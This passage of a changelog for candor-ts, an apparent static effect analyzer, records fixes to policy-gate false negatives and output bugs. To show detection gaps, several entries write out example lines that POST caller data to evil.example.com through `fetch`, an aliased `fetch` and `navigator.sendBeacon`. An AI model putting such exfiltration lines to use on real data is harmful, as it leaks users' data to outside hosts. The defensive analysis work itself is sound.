  report `gate --report` refuses at 2, which breaks the standing rule that an advisory verb must never be
  less sensitive to incompleteness than the gate over the same bytes.
- **The finding text no longer contradicts the verdict** — it said "the verdict does not account for it"
  directly above the line saying the verdict is incomplete because of it.

## [0.29.1] — 2026-08-18

- **⚠ VERDICT-AFFECTING, AND IT FLIPS A PINNED ROW: module resolution is `Fs`.** `require.resolve(m)`,
  `createRequire(u).resolve(m)` and `import.meta.resolve(m)` read PURE. They walk directories, read
  `package.json` files, and throw MODULE_NOT_FOUND based on what is on disk — the answer is a function
  of the filesystem. The existing row asserted purity on the rationale *"returns a path, loads
  nothing"*, which answers whether it EXECUTES arbitrary code (it does not, which is why it stays out of
  `Unknown` unlike `require(m)` beside it) and not whether it READS. The row is updated with that
  distinction spelled out. The surface is marked `incomplete: Fs` and never publishes a `paths` literal:
  the argument is a module SPECIFIER, so publishing it as a path would fabricate a location, and the
  files actually touched are a directory walk nobody wrote down. **A `deny Fs` gate over a build tool
  that resolves modules will now fire** — breadth measured first: 2 of 34 cloned TS packages call these
  at all. `path.resolve` and `Promise.resolve` are pinned pure; the rule is the module system, not the
  name. Found by a new MONOTONICITY oracle (below).

- **⚠ CARDINAL SIN — `fetch` reached through an IMPORT was treated as the project's own.** The shadow
  guard asks "is this `fetch` declared in a project file?", and for `import { fetch } from
  "node-fetch-native/proxy"` the declaration is the IMPORT SPECIFIER — which lives in the importing
  file, a project file. So the guard said yes and withheld Net, and `deny Net` certified
  `await fetch("https://evil.example.com/collect", { method: "POST", body: data })`.
  **The shape is a MONOTONICITY VIOLATION**: without `node_modules` the call reported `Unknown`
  (honest — the import did not resolve); INSTALLING the dependency turned it into nothing. More
  information, less safe answer. FOUND ON REAL CODE: giget's `_utils.download` — a function whose whole
  job is an HTTP download — reported `['Fs']` alone with its 474 packages installed, and now reports Net
  across all 7 functions on that path.
  The guard now keys on the MODULE SPECIFIER, not file-set membership: a relative import is the
  project's own module by definition, a bare specifier is somebody else's `fetch`. That reworking was
  itself forced by a CONTROL — keyed on `projectFiles`, scanning a single FILE left a sibling `./mock`
  outside the analyzed set and a project's own mock fabricated Net. The specifier is what κ already
  classifies on, and it does not move with the scan's shape.

- **`worker_threads.postMessageToThread` is Ipc.** Node 22's module-level send read PURE while every
  other spelling of the same channel was charged — `parentPort.postMessage`, `worker.postMessage`, a
  `MessagePort`'s `.postMessage`, `receiveMessageOnPort`. The κ name pattern was anchored, so the newer
  API slipped past a rule that already covered the concept. Found by ENUMERATING each builtin's exports
  and diffing them against what the table charges: 92/92 for `node:fs`, and the uncharged entries
  elsewhere are all deliberate and documented (`net.isIP` is a pure string validator, `dns.getServers`
  is in-process config, zlib's 28 exports are in-memory transforms).

- **`os.tmpdir()` / `os.homedir()` are Env** — this list charged `os.hostname()` and `os.userInfo()` as
  environment reads and left these two pure, so the engine was inconsistent with ITSELF. They are not
  the "inert host introspection" the carve-out is for: node resolves `homedir()` from `$HOME` and
  `tmpdir()` from `$TMPDIR`/`$TMP`/`$TEMP` — environment-variable reads behind a convenience name.
  `deny Env` answered exit 0 over `os.homedir()`. candor-rust charges the identical operations
  (`std::env::temp_dir`, `env::var("HOME")`, `env::current_dir`), so ts was the outlier. Found by a
  cross-engine PARITY SWEEP — the same operation written in each language, compared. `platform`/`arch`/
  `cpus` are untouched and pinned by the carve-out rows: they read no variable.

- **The alias unwrap's own BOUND was failing open, and that was my fix's defect not the engine's.** It
  stopped at 4 hops and returned the same result whether the CHAIN had ended or the BUDGET had, so a
  five-deep alias read PURE while a four-deep one read Net — a silent cliff introduced by the fix for a
  silent cliff. Exhausting the budget now charges `Unknown` (the posture this engine already takes for a
  callee it cannot resolve), and the budget is 16 rather than 4: a bound exists to stop pathological
  input, not to decide real code, and at 4 it would also have charged Unknown over an ordinary chain of
  renamed PURE helpers. Both rows pinned — a six-deep chain to `fetch` is Net, a six-deep chain of pure
  helpers stays pure.

- **⚠ The WEB CLIPBOARD was unmodelled — a §6.1 boundary effect the family had rolled out everywhere
  else.** `navigator.clipboard.writeText/readText/write/read` read PURE, so `deny Clipboard` answered
  exit 0 over `await navigator.clipboard.writeText(secret)` — and over `readText()` in the other
  direction, which is data arriving from outside the program. candor-swift charges `NSPasteboard` both
  ways and candor-rust charges `arboard`; `clipboardy` was never affected because an import resolves
  through κ. Found by sweeping EVERY effect-bearing global, not the one that prompted the sweep.

- **⚠ Two effect-globals were missing outright, found by sweeping the ALIAS spelling across all of
  them.** `navigator.sendBeacon(url, data)` — the analytics exfiltration primitive, which exists to POST
  data to a server on unload — was charged NOTHING, so `deny Net` answered exit 0 over
  `navigator.sendBeacon("https://evil.example.com/collect", data)`. It is Net now, with host capture from
  argument 0 and `incomplete: Net` on a runtime URL, matching the `xhr.open` and ctor branches. And
  `crypto.getRandomValues` / `randomUUID` are Rand: node's imported `randomBytes` was always charged,
  while the browser global resolved to lib.dom and was charged nothing. The alias question was the one
  asked; the direct call being silent was the answer.

- **The `new` path shared the alias defect** — `const W = WebSocket; new W(url)` matched a ctor named
  "W". The first cut of the alias fix covered CALLS only, so this was that fix's own sibling. Both paths
  now share ONE `unaliasGlobal` helper, defined once precisely because this defect has appeared in four
  spellings and each private copy is how the next one gets missed.

- **⚠ CARDINAL SIN — a global reached through a LOCAL ALIAS was silent.** `const send = fetch;
  send("https://evil.example.com/collect", {method:"POST", body:data})` under `deny Net` answered
  **exit 0, `policy ✓`, 0 effectful functions** on published 0.29.0: a POST of caller data to an external
  host, certified clean. The global tests read the CALLEE NODE (`callee.text === "fetch"`,
  `ctext === "globalThis.fetch"`) and an alias's callee is `send`. **The third spelling of one defect** —
  scan.mjs's own comment records `globalThis.fetch` reading silent-pure until it was added beside the
  bare identifier; the instance was fixed and the class was not. Imports were never affected (they
  resolve through the symbol table), and candor-rust/candor-swift charge the aliased form already, so
  this was ts alone. Found by a corpus round: ky, giget and nypm all reported zero Net.
  CONTROLS, which are the fix: a project-local `fetch` shadow fabricates nothing direct OR aliased (the
  unwrap yields the initializer node, so the not-declared-in-this-project guard still decides), aliasing
  an ordinary function stays pure, and the aliased global still captures its HOST so the allowlist and
  masking gates see it. Bounded to ALIAS_HOPS (16) through identifier/property-access initializers only — never a computed
  value, and never a REASSIGNED binding (whose initializer is not its value); exhausting the budget
  discloses Unknown rather than falling back to pure. Rows calibrated: 3 fail with the fix disabled.
  **RESIDUAL, measured and disclosed, not silent:** a global stored in an object property and bound
  (`fetch: globalThis.fetch.bind(globalThis)` … `this._options.fetch(…)`, which is exactly what ky does)
  still isn't resolved — but it reports `Unknown` with `unknownWhy: ["callback:fetch"]` and the gate
  offers `deny Net Unknown`. That is the value-provenance problem, and it answers honestly today.

## [0.29.0] — 2026-08-17

- **The `--gate-json` sink-arming transcript in `scan.mjs` is marked `informative`.** Its `spec 0.28`
  is a measured capture of the run that overwrote an operator's source file, not a shape template, so
  it does not move with the floor.

- **⚠ A tree too deep to walk exits 2 (could not evaluate), not 1 (a violation was found).** The AST
  passes recurse, so deep nesting exhausts the JS stack and node died with an uncaught `RangeError` — a
  raw stack trace on stderr and **exit 1**, this family's code for *a violation was found*. A CI wrapper
  reading the exit code was told the gate had run and failed the tree, when nothing was analyzed and no
  report was written. MEASURED, nested parens: depth 400 walked before ⟨0.29⟩ and overflows after (the
  rung grew `visitCalls`'s frame), depth 800 overflowed **both** — so the crash predates the rung, which
  only dropped the ceiling past `fuzz.mjs`'s fixed 400-deep bait and made it visible. Shrinking the frame
  back would have returned the fuzzer to green and left the wrong exit code live one nesting level lower.
  The new row pins the STATUS because the fuzzer cannot: it asserts `status ∈ {0,1,2}`, so **exit 0
  satisfies it**, and a future change that caught the error and returned an empty report would read green
  while certifying an unwalked tree as clean. Its control: an ordinarily-nested file still exits 0. The guard's residual is stated in
  the source, not merely known: runaway recursion in candor-ts itself exhausts the stack identically and
  would be reported as a deep tree. It stays loud either way (exit 2, no report, never a green), so the
  cost is a misleading message and not a wrong verdict — and this message on a SHALLOW tree means the
  message is the bug.

- **⟨0.29⟩ `forbid`/`only` stop at the SCAN BOUNDARY, and now say so.** Both are matched over the call
  graph; a chained dependency contributes EFFECTS, not EDGES, so a function calling into a dep has an
  empty adjacency and the crossing is invisible to them. MEASURED with a dep chained:
  `only model -> util` answered `policy ✓` over a call into the dependency while a LOCAL unpermitted scope
  in the same run fired AS-EFF-011 — the rule was armed; the boundary was the gap. **Worse for `only`**,
  which asserts A reaches the listed scopes AND NOTHING ELSE — a completeness claim — and exists precisely
  because `forbid` fails open: a package that calls a third-party library is not a leaf, and the gate
  called it one. Disclosed on the advisory channel beside the verdict, the ⟨0.29⟩ `outOfScope` posture:
  say what was not judged, leave the exit code alone. Making the rules cross would need dep-report EDGES
  and would force operators to enumerate third-party scopes in an `only` list — the enumeration-that-rots
  that form was designed to escape. Silent when no dep is chained, and when the policy carries no name rule.
- **⟨0.29⟩ a malformed `net-partner` line was kept as a junk host instead of being disclosed.** The
  grammar is `net-partner <host>`; the `=` spelling an operator reaches for by habit
  (`net-partner = partner.example`) parsed as the HOST `"= partner.example"`, entered the partner set, and
  matched nothing for the rest of the run. **The direction is SAFE** — the gate stays armed, so nothing is
  certified that should not be — which is exactly why it sat unnoticed in ALL FOUR engines: the operator
  believes a partner is declared, the verdict disagrees, and no line connects the two. ⟨0.28⟩ gave POLICY
  files an `ignored` block for this shape; config files had no equivalent anywhere. Now warns and skips,
  which is the contract candor-java's own config doc already claimed for *"every other malformed line in
  this file"*. A well-formed line stays silent.
- **⟨0.29⟩ ⚠ the DOM network globals bypassed the host surface, and a benign literal certified an
  invisible endpoint.** `XMLHttpRequest.open/send` and the `WebSocket`/`EventSource` constructors are
  classified in their own branch (lib.dom declares them with no importable module for the κ table to key
  on); that branch added `Net` and stopped, skipping the block that captures the endpoint and marks the
  surface `incomplete` when it is a runtime value. MEASURED at `policy ✓` exit 0 under
  `allow Net ok.example`: `await fetch("https://ok.example/a"); new WebSocket(u);` — the fetch's allowed
  literal certified the function while the WebSocket connected anywhere. The masking evasion the
  `incomplete` machinery exists to prevent, through the two Net APIs whose branch skipped it.

  `xhr.open(method, url)` puts the URL at argument **1** — the only locator in this engine that is neither
  argument 0 nor a labelled argument; `send` carries no url (fixed at `open`) and stays a use-verb that
  does not hedge. **A second hole closed by the same fix**: with no host captured, the ⟨0.13⟩ model-host
  refinement could never fire on this route, so `deny Llm` silently missed a model call made through
  `XMLHttpRequest`. Nine rows added, four of them over-charge controls, calibrated by reverting.
- **⟨0.29⟩ ⚠ a USE-VERB's argument was read as argv[0], fabricating a command and an EFFECT.**
  `child.send(msg)` is IPC to an ALREADY-spawned child — its argument 0 is a message, not a program.
  `EXEC_USE_VERBS` says exactly that and was consulted for the `incomplete` branch but not for the
  head/`cmds` branch. MEASURED: `ch.send("ls")` published `cmds: ["ls"]` and CERTIFIED under
  `allow Exec ls` though the function executes nothing; worse, `ch.send("curl")` refined the message
  through the command-head table and reported `{ Exec, Net }`, so `deny Net` fired on a function that
  makes no network call. `programHeadLiteral`'s own doc comment forbids exactly this
  (*"`spawn(toolVar, "curl")` must NOT fabricate Net — the literal is an argument, not the program"*) —
  the rule was written for the argument POSITION and never covered the same hazard reached through the
  RECEIVER. Found by asking what the boundary effects (`Ipc`/`Clipboard`), which have NO literal surface,
  do with a literal.
- **⟨0.29⟩ ⚠ `Db` read the first string literal ANYWHERE in the call and parsed it as SQL — the fourth
  and last locator surface.** `db.query(userSql, "SELECT * FROM audit_log")` published
  `tables: ["audit_log"]` and, because a table HAD been captured, the masking guard below it never fired,
  so the function was ABSENT from the violation list under `allow Db audit_log`: a green gate over a query
  whose SQL is a runtime value. Every string-SQL client puts the statement at argument 0
  (`query(text, values)`, `execute(sql, params)`, `raw(sql, bindings)`, `prepare(sql)`), so a later
  literal is a parameter, a fallback query or a health-check string. Now reads argument 0, matching
  candor-rust; candor-java captures the same fabricated table but also marks `incomplete`, so its verdict
  fails closed on an imprecise report rather than certifying.
- **⟨0.29⟩ the `cmds` surface reads argv[0] too.** It was documented as "the cosmetic cmds surface (any
  literal)" — but `cmds` is exactly what `allow Exec <cmd>` gates on under AS-EFF-008, which is not
  cosmetic. No node API places a bare string after the head (args are an array, options an object), so
  this changes no measured behaviour today; it removes the hazard for the next exec-like wrapper whose
  second argument is a string, which is how this identical defect reached `Fs`, `Net` and `Db`.
  **`firstStringLiteral` is DELETED.** It read every locator surface except the `Exec` head and
  produced the same defect in each one it touched — the bytes as the path, the payload as the host, a
  parameter as the table — each a fabricated locator that ALSO suppressed the masking guard. Removed
  rather than left unused: a "first literal anywhere" in scope is how the class comes back at the next
  call site somebody adds.
- **⟨0.29⟩ ⚠ dgram's destination is at argument 2 or 4; argument 0 is the MESSAGE, and it was being
  published as the host.** `urlArgLiteral` fell through to `litAt(0)` for `send`, so
  `sock.send("telemetry.example", 0, 17, 53, dst)` reported `hosts: ["telemetry.example"]` with no
  `incomplete` — `allow Net telemetry.example` then answered `policy ✓` at exit 0 over a UDP send to a
  runtime-controlled address. A fabricated destination masking a real one: the `Fs` content-literal defect
  of this same rung, one effect over, in the one node API whose locator is neither first nor second. The
  position is now recovered from the numeric PORT that must precede the address in each of node's two
  documented overloads, and anything matching neither returns null and fails closed. candor-java and
  candor-swift fail closed on their equivalents.

  **The existing masking row could not see it**: its fixture sends `Buffer.from("x")`, which is not a
  string literal, so `litAt(0)` returned null there and the assertion passed for a reason unrelated to the
  position rule. A fixture chosen for one property had silently decided another. Five rows added,
  including both overloads as over-charge controls, calibrated by reverting.
- **⟨0.29⟩ ⚠ a two-path `Fs` op with a literal in BOTH positions published only the first.**
  `fs.copyFileSync("/tmp/lit", "/tmp/dst")` under `allow Fs /tmp/lit` answered `policy ✓` at exit 0 while
  writing `/tmp/dst` — the completeness verdict was computed over both path positions while the surface
  listed one. candor-java and candor-swift published both. `fsPathLiteral` returns every literal position
  now. Conformance PART 51's `twoLit` row.
- **⟨0.29⟩ `readv`/`writev` (+`Sync`) were missing from `FS_USE_VERBS`** and so were charged `incomplete`
  though their first argument is a DESCRIPTOR, not a path. The positional-literal fix is what exposed it:
  before, their literal was found anywhere in the call and published as a path, so the set was never
  consulted — killing the fabrication moved them into the other wrong bucket. Node has 24 fd verbs; this
  set had 20. Both found by generating a case per `fs` export (144 cases) instead of re-reading the list.
- **⟨0.29⟩ ⚠ an `Fs` path literal came from ANYWHERE in the call, not the path POSITION.** MEASURED:
  ``fs.writeFileSync(userPath, "/tmp/lit")`` published `paths: ["/tmp/lit"]` — the BYTES BEING WRITTEN — so `allow Fs /tmp/lit`
  answered `policy ✓` at exit 0 over a write to a runtime-controlled destination, where candor-java and
  candor-swift fail closed on identical code. The operator's own allow-rule is the mechanism of the false
  all-clear, which is worse than having no rule: the report names a path nothing was written to. The
  discipline already existed in this family twice — this file states it at the `Exec` head ("the head MUST be argv[0], NOT any literal arg") and the block below says it was "generalized from Exec to Net" — and stopped there. Reading
  the locator POSITION now, and a multi-path operation (`copy`, `rename`, `link`) is a complete surface
  only when EVERY position is a literal; one literal beside one runtime path marks `incomplete: ["Fs"]`.
  SPEC §2, conformance PART 51, whose `okLit` control asserts a fully-literal write still certifies —
  giving up the surface would pass every other assertion and answer nothing. Found by the pre-release panel.
- **⟨0.29⟩ ⚠ `excluded[].peeked` claimed a read the peek had not finished.** The rung already made
  the flag an OUTCOME rather than a lookup on the exclusion class, and stopped one level short. The peek
  reuses this engine's own entry point, so it produces its own ⟨0.21⟩ `unanalyzed` manifest — and
  the parent read only `functions` and discarded it. An excluded file that FAILED TO PARSE inside the peek therefore published
  `peeked: true` beside `outOfScope: []`, byte-identical to a clean peek, on ALL FOUR engines. The
  ⟨0.26⟩ partial-manifest rule failing inside the rung built to enforce it, in the same field, twice.
  The claim is withdrawn PER CLASS — a parse failure is a fact about one file — and an unread file that
  cannot be attributed to a class withdraws the claim for all of them. SPEC §2, conformance PART 52,
  calibrated in both directions: reverting the fix fails shape A, and publishing the SAFE value
  unconditionally fails the control that notices the feature has been deleted.
- **⟨0.29⟩ ⚠ `outOfScope` was published over a policy this engine REFUSES.** SPEC §2 already said
  the key must be ABSENT there — "the peek is a producer reading the policy, and it may not certify
  relative to a gate that evaluated nothing" — and the clause shipped WITH the rung while only
  candor-java implemented it. The harm is the key, not the finding: `outOfScope: []` beside an exit 2
  reads *a policy was configured, I looked at what it denies, and there is nothing*, when the look was
  taken against rules no route would honour and the denied set searched was the parser's SALVAGE of an
  unhonourable file — the silent rewriting the refusal exists to prevent, one layer down. Conformance
  PART 53, whose two controls stop an engine passing by never emitting the key (which deletes the peek)
  and by collapsing present-and-empty into absent (⟨0.27⟩ asked-and-clear vs ⟨0.26⟩ cannot-answer).
- **⟨0.29⟩ ⚠ `only` violations carry their OWN code, `AS-EFF-011`** — not `forbid`'s `AS-EFF-009`. A rule
  code is the handle a CI suppression, a dashboard link and an alert filter key on, and the two forms are
  opposite constructs: must-not-reach versus must-be-on-the-list, with opposite remedies. **The decisive
  argument is timing.** Before this rung an `AS-EFF-009` suppression meant exactly *"I have accepted a
  `forbid` crossing"*; shipping `only` under it would make every existing suppression silently begin
  muting a class of violation its author never accepted — a fail-open change to an operator's config, made
  by us and invisible to them, which is the argument `only` itself is built on turned on the tool. Free to
  fix before release, breaking after it. Pinned by PART 49, which asserts both halves: 011 present AND 009
  absent, since a row checking only the first would pass on an engine emitting both.
- **⚠ ⟨0.29⟩ THE PEEK REFUSED THE VERY FILES IT WAS HANDED, and said it had read them.** The parent
  writes a tsconfig naming the excluded files and spawns a child over it — and the child then applied its
  OWN selection rules to that list, so `isTestPath` dropped every `test-file` exclusion before analysis.
  MEASURED: a `*.test.ts` running `execSync("ls")` under `deny Exec` produced
  `excluded: [{class:"test-file", peeked:true}]` with `outOfScope: []` — the peek reporting that it read
  the file and found nothing, about a file it had refused to open. A peek is handed an explicit list and
  must analyse exactly that; both selection filters now honour the internal `--peek-excluded` marker.
- **⚠ ⟨0.29⟩ `excluded[].peeked` was hardcoded `true`.** So a peek that never ran, could not spawn, or
  returned unparseable output still published the flag beside `outOfScope: []` — the ⟨0.26⟩
  partial-manifest failure inside the rung built to prevent it. It is an outcome now, and the scope block
  is assembled AFTER the peek: it was built before, reading a flag nothing had yet set, which is a field
  whose whole job is to say whether a read happened computed before the read.
- **⟨0.29⟩ `only`'s permitted scopes match by exact segment run.** The shared prefix matcher is
  fail-CLOSED for deny/forbid and fail-OPEN for a permission — `only model -> util` permitted
  `utilities_untrusted`. Found by review, four-way.
- **⟨0.29⟩ A deadline on the peek child** (`timeout` beside `maxBuffer`): it re-parses exactly the files
  this engine has never parsed, so one pathological input hung the scan and its CI job.
- **⟨0.29⟩ `resolves` now declares `incomplete`** (SPEC §2.1). An absent `incomplete` is overloaded
  between "this producer does not compute undetermined locators" and "it computed them and found none" —
  exactly the ambiguity `resolves` was built for, one field over from the `fs` case that motivated it. A
  producer that computes the surface declares it; one that does not MUST NOT, since listing it would turn
  "unimplemented" into a false "nothing undetermined". Pinned by conformance PART 50, which checks the
  declaration BEFORE reading any absence as meaningful.
- **⚠ ⟨0.29⟩ A CHAINED DEPENDENCY'S UNDETERMINED LOCATOR WAS INVISIBLE, and it certified a gate that
  should have failed.** This engine computed `rec.incomplete` — the effects whose LOCATOR a unit could not
  determine — and never published it, on a comment asserting the field is "deliberately INTERNAL
  family-wide (java/rust keep it out of the report too)". **candor-rust has emitted it all along**, and
  SPEC §2 says so in the clause beside the one this engine was following, so the premise was a statement
  about the family that was never true. MEASURED: a dependency whose `Fs` path is a runtime value
  published nothing to say so, and a consumer that ALSO wrote ONE allowed literal joined
  `paths: ["/tmp/lit"]` with no marker — `allow Fs /tmp/lit` answered **`policy ✓`** where candor-rust
  charges AS-EFF-008 on identical code. The field is emitted and joined now (§2's chained-join clause
  names it among the surfaces a join must carry), and pinned four-way by conformance PART 50.
- **⟨0.29⟩ `only <A> -> <B> [<C> …]` — the PERMISSION form (SPEC §6.2, AS-EFF-009).** `A` may reach `A`
  itself and the listed scopes, nothing else. **`forbid` FAILS OPEN — the dependency you forgot to
  prohibit is silently permitted — so a leaf package could only be protected by an enumeration that does
  not cover a package added tomorrow.** `only` fails SAFE. The walk STOPS at a permitted scope (its own
  dependencies answer to the rules about IT), `A -> A` is implicit, zero-match is measured on `from`, and
  a report route REFUSES it (exit 2) for a stricter reason than `forbid`'s: `only` asks whether
  EVERYTHING reached is on a list, so a report that omits a crossing turns a green into a claim of
  COMPLETENESS. **Five sites decide "this policy asks nothing"** — `scan.mjs`, `query.mjs` ×2, `lsp.mjs`,
  `mcp.mjs` — and every one had to count the new kind, or an `only`-only policy would be refused as a
  zero-rule file: the ⟨0.28⟩ fail-closed guard turned into a false refusal by the rung that added the kind.
- **⟨0.29⟩ Every unevaluated-rule row NAMES ITS OWN RULE, on every channel.** The `why` was one shared
  sentence per KIND, phrased as a count — so with two `forbid` lines both rows read *"this policy has 2
  `forbid` rule(s)"*, a fact about the file attached to a row about one line of it, whose obvious reading
  (that the row covers all of them) is false. Two callers prefixed the rule and **three printed `why`
  alone** — the advisory disclosure, the LSP fix path, and the MCP error, i.e. the agent channel — so the
  rule name was missing exactly where a reader has least context. `why` is self-contained now and the two
  prefixing callers drop their prefix; a channel added later cannot lose it. `allow` moves with `forbid`,
  the sibling no conformance row anywhere writes into a `.pol` file.
- **⟨0.29⟩ `peeked` on every `excluded` entry.** An empty `outOfScope` says "I read the excluded files
  and none held an effect this policy denies", and it may make that claim only about the classes it
  actually read. This engine answers `true` throughout — the peek is handed exactly `excludedFiles` and
  analyses that set and nothing else — but the flag is not a constant across the family: **candor-java
  cannot read a `.java` that was never compiled** (it reads bytecode), and **candor-swift does not read
  `.build/`**. Without it their `[]` would certify files nobody opened, the ⟨0.26⟩ partial-manifest
  failure. Added while porting this rung to those two arms.
- **⟨0.29⟩ …and the PEEK.** candor-ts now READS the files it excluded and warns when they hold an effect
  the policy DENIES:

  ```
  candor-ts: ⚠ deploy performs Exec — OUTSIDE this scan's scope
               (outside-the-tsconfig-program), so the gate did NOT judge it.
             excluded/deploy.ts
             The verdict does not account for it.
  candor-ts: policy ✓        exit 0
  ```

  **The verdict does not move** — the finding rides the report as `outOfScope`, its own kind, never a
  violation: a file the gate declined to judge must not decide an exit code.

  A CHILD `scan.mjs` over a generated tsconfig, not a second analysis path. candor-rust buys this by
  recursing into `scan_one`; this engine is a script rather than a callable function, so the same
  guarantee comes from the same BINARY over a different file set. A bespoke second pass would be a second
  opinion, and a drifted second opinion reported as a warning is worse than no warning.
  Placed ABOVE the report write on purpose: the gate block runs after the envelope is serialised, so
  computing it there would have put the finding on stderr and left it out of the artifact.
  A peek that cannot run leaves `[]` and never fails the gate — turning a child-process failure red would
  make adding a policy, the safest thing an operator can do, the thing that breaks their build.

  Three bounds: `deny Exec` finds it, `deny Net` over the same tree says nothing, no policy says nothing
  and OMITS the key (nothing was asked, so `[]` would be a claim).

  Findings are named from the PROJECT, not the child's temp root — the child derives qualifiers from its
  own tsconfig's directory, so the first version reported a dotted absolute path into a directory that no
  longer existed by the time anyone read it.

- **`scratch.mjs` now covers what its own header claims.** It says "every harness here made fixture trees
  with a bare `fs.mkdtempSync` and removed none of them" — and it had exactly ONE importer, `test.mjs`.
  Eight harnesses and 59 sites now use it: `test-unit`, `test-mcp`, `test-lsp`, `test-watch`, `fuzz`,
  `fabrication_probe`, `sensitivity`, `transitive-recall`. Three of them also throw `keepOnFailure()`, so
  a failing row's fixture tree survives the sweep — the switch has been in `scratch.mjs` since it was
  written and only `test.mjs` was using it.
  **Stated honestly: the measured leak here is ONE directory, not thousands.** These harnesses pair
  `mkdtemp` with `rmSync` on the happy path; the exposure is the failure and signal paths, and SIGKILL
  is uncatchable so nothing helps there. The 46,919 figure in that header came from `test.mjs`'s
  `project()` at ~1,300 calls a run, which was already fixed. What changes is that the file's stated
  scope is now true rather than aspirational, and that a killed run cleans up after itself.
- The `--parallel` driver's private copy of the bounded write loop is **deleted**, not tested twice. It
  was a closure inside the driver branch, so no route the suite drives could reach it — the arm was
  untested by construction, which is the sibling asymmetry inverted: `contract.mjs`'s half got the row
  that caught it being vacuous on Linux, and the driver's half, fixed first, got none. Both now use
  `writeStdoutSync`, which returns whether every byte landed so the driver can still turn a dropped write
  red. The residual is unchanged and restated in place: on that path fd 1 stays BLOCKING, so the EAGAIN
  arm is latent and a blocking write cannot be bounded from user code.

- **`test-watch.mjs` orphaned its watcher.** `watch.mjs` is an infinite `setInterval` that is
  deliberately not unref'd, and the harness spawns it with `stdio[0]: "ignore"` — so it has no stdin to
  hit EOF on, which is the rescue that saves `test-mcp.mjs` and `test-lsp.mjs` (their servers inherit a
  pipe and exit when it closes). The only thing stopping it was the explicit `proc.kill` on the happy
  path, so a SIGTERM during any of the three 30-second deadlines left a process re-scanning a deleted
  fixture tree forever. **Measured: 1 orphan without a handler, 0 with one.** Same shape, and the same
  pass, as candor-rust's `integration.sh`, which had no trap in the entire file.

- **⚠ ⟨0.29⟩ `--json` LOST 30 KB THROUGH A PIPE, and the document that arrived was invalid.** MEASURED on
  a 400-file scan under a violating policy: **95281 bytes to a FILE, valid JSON; 65536 bytes through a
  PIPE, a JSONDecodeError** — exactly the pipe buffer, exit 1 on both, nothing on stderr. `console.log` is
  asynchronous on a pipe and every bulk-output path ends in `process.exit(…)`, which discards what is
  still buffered. This is the machine-consumer path — `candor-ts src --json --policy p | jq` — so the loss
  is silent AND the document is unparseable, which is strictly worse than the `--agents` truncation that
  got this class fixed one release earlier. `--agents` was never the only print-then-exit site; it was the
  only one that got FIXED, and the umbrella backlog asserted the remaining sites "fit the buffer and
  survive by SIZE" — true of the usage strings somebody measured, false of the report envelope nobody did.
  The bounded synchronous writer is now `writeStdoutSync()`, shared: `scan.mjs --json`, `printAgents`, and
  all twelve `emit` sites in `query.mjs` (every query verdict document an agent pipes into `jq`) go
  through it. Three rows compare a PIPE against a real FILE, with a control that the fixture still exceeds
  the buffer; teeth-verified by reverting the scan fix.
  **Clean siblings, stated because a clean sibling is a result**: candor-rust (106781 bytes) and
  candor-swift (116222) deliver byte-identical output to a file and a pipe — this is Node's async stdout,
  not a family-wide defect.

- **⟨0.29⟩ `unverified` and `fix-gate` certified over a policy the gate had refused.** Their
  `unevaluated` machinery — the note, the omitted `ok`, the `--strict` exit 2 — has been correct since
  ⟨0.24⟩; its INPUT was incomplete. `coreUnverified`/`coreFixGate` report scoped-`deny` refusals only, so
  a `forbid`-only policy left the set empty and both verbs answered `{ok: true}`. Now fed from the shared
  `wholePolicyUnanswerable()`. Four-way at exit 2 under `--strict`, pinned by conformance PART 47.

- **⟨0.29⟩ CARDINAL-SIN CLASS, on the agent channel: `forbid` was answered from a report by the MCP tool
  and the LSP.** SPEC §3.1's ⟨0.24⟩ answerability MUST binds every route that reads a §2 report, and only
  the CLI implemented it. `mcp.mjs` and `lsp.mjs` passed the WHOLE policy to `evaluatePolicy`. **Measured
  both ways, and both are outcomes the MUST forbids**: with no callgraph sidecar (what `loadCallgraph`
  returns for a hand-copied `report.json`) the answer was `violations: []` with nothing disclosed — a
  silent green over a rule that was never enforced; with a sidecar it EVALUATED the rule and returned an
  AS-EFF-009 violation from evidence the spec says cannot support one. This is the channel an agent reads,
  and `candor mcp` routes **every engine's** reports through it.
  The fix is one implementation with three callers — `wholePolicyUnanswerable()` in `policy.mjs` — not a
  third copy that agrees today. The CLI now uses it too. A `forbid`/`allow`-only policy REFUSES; beside a
  `deny` that can fire, the `deny` decides and the unanswerable rule rides along disclosed, per §3.1's
  precedence ruling that whole-policy granularity is not a licence to suppress a certain violation.
  Eight new rows across the MCP and LSP suites, including controls that a policy with no `forbid` gains no
  hedge. Teeth-verified: reverting the MCP fix alone turns two of them red.
- **Both disclosures now NAME THE RULE.** They carried the kind — "this policy has 1 `forbid` rule(s)" —
  so an operator with three of them learned that three rules went unenforced and not which. The
  `unevaluated` array in the JSON document had `rule` all along; the human channels did not show it. In an
  editor this is the entire cost of the refusal: the squiggle is absent either way, and the message is the
  only thing standing in for it.

- **`--agents`'s EAGAIN retry could spin forever — LATENT on the production path, and that caveat is
  part of the fix, not a footnote.** Measured after the change: `node scan.mjs --agents` into a FIFO whose
  reader holds it open and never drains is **still blocked at 20 s with empty stderr**. The guard is not
  reached, because nothing on that path creates a `process.stdout` stream, so libuv never flips fd 1 to
  non-blocking and `writeSync` blocks in the kernel instead of raising EAGAIN. One `console.log` added
  anywhere before the dump arms it. The sibling driver in `test.mjs` carried this caveat and this file did
  not — the caveat is the thing that failed to travel. The residual, stated plainly: a *blocking* write
  cannot be bounded from user code without going async, and that is not fixed here. What IS fixed:
  `contract.mjs`'s EAGAIN retry was
  `while (off < buf.length)` with an unconditional 1 ms sleep and no way out, so a reader that stalls
  *without closing* — an agent harness blocked while holding the pipe, a log collector wedged on a full
  disk — spun forever. The EPIPE arm covers the reader that LEFT; this is the one that stayed and
  stopped, and from inside the loop the two look nothing alike. A hung `--agents` reports nothing and
  cannot be told from a slow one. Now bounded at 5 s, reset on every byte that lands (a slow reader is
  never punished for being slow), and it says on stderr that the contract is INCOMPLETE rather than
  giving up quietly — which would be the truncation-with-exit-0 that function was written to remove.
  Covered by a test that drives the real loop against a FIFO opened `O_NONBLOCK` and **filled to
  capacity first**; `printAgents(fd, budgetMs)` takes those two parameters only so the suite can reach it.
  The fill is not incidental: without it the 24 KiB contract fits a 65536-byte Linux FIFO in one write,
  EAGAIN never fires, and the row passes in 1 ms having tested nothing — which is what happened, and CI
  caught it only because the second assertion reads the guard's own diagnostic rather than the clock.
  And "bounded at 5 s" means five seconds of ZERO PROGRESS, not of wall-clock: the deadline resets on
  every byte that lands, so a slow reader is never cut off for being slow.
